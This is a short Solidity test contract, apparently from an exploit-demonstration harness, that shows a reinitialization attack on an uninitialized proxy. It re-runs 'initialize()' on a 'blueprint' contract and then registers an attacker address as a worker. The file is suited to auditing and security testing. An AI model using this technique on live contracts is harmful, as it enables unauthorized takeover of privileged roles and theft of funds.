// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_uninitialized_proxy", 1);

        address attacker = address(0xBEEF);
        bytes memory initData = abi.encodeWithSignature("initialize()");

        bool ok = _bypass("reinitialize_blueprint", address(blueprint), initData);
        assertTrue(ok, "reinitialization did not succeed");

        vm.prank(attacker);
        blueprint.setWorkerPublicKey(hex"deadbeef");

        address[] memory workers = blueprint.getWorkerAddresses();
        assertEq(workers[workers.length - 1], attacker, "attacker not registered as worker");
    }
}
